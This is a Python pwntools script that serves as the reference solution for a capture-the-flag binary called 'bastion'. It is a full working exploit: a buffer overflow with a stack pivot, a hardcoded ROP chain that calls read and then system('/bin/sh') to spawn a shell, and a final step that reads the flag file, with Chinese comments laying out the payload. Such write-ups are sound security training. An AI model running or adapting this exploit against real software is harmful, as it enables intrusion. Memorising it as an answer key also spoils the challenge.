#!/usr/bin/env python3
"""bastion 参考解（栈迁移版）

本地:  cd source && python3 ../writeup/solve.py
远程:  python3 solve.py REMOTE 127.0.0.1 10003
"""
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BIN = './bastion'
elf = ELF(BIN, checksec=False)

# 附件是 strip 过的，地址是 objdump/ROPgadget 找出来的固定值
CMD = 0x405040
SCRATCH = CMD + 0x90            # 链只用到 cmd+0x88，后面这截空着
POP_RDI = 0x401186
POP_RSI_R15 = 0x40118B
POP_RDX = 0x401192
LEAVE = 0x401512                 # run_command 结尾的 leave; ret
SYSTEM = elf.plt['system']
READ = elf.plt['read']


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)


io = start()
io.recvuntil(b"$ ")

# cmd 里的布局：前 0x30 字节会被 memcpy 复制到栈上
#   0x00-0x20  buf 填充
#   0x20-0x28  saved rbp -> cmd + 0x28（第二次 leave 时 rsp 落到这里）
#   0x28-0x30  saved ret -> leave; ret（把 rsp 迁到 cmd + 0x30）
#   0x30+      ROP 链
payload = b'A' * 0x20
payload += p64(CMD + 0x28)
payload += p64(LEAVE)
payload += p64(POP_RDI) + p64(0)                    # read(0, scratch, 0x10)
payload += p64(POP_RSI_R15) + p64(SCRATCH) + p64(0)
payload += p64(POP_RDX) + p64(0x10)
payload += p64(READ)
payload += p64(POP_RDI) + p64(SCRATCH)              # system("/bin/sh")
payload += p64(SYSTEM)

assert len(payload) <= 0x100, len(payload)

io.send(payload)

sleep(0.3)
io.send(b"/bin/sh\x00")     # 链里的 read 只认 16 字节，不用带换行

sleep(0.3)
io.sendline(b"cat /flag")

if args.INTERACTIVE:
    io.interactive()
else:
    print(io.recvall(timeout=3).decode(errors="replace"), end="")
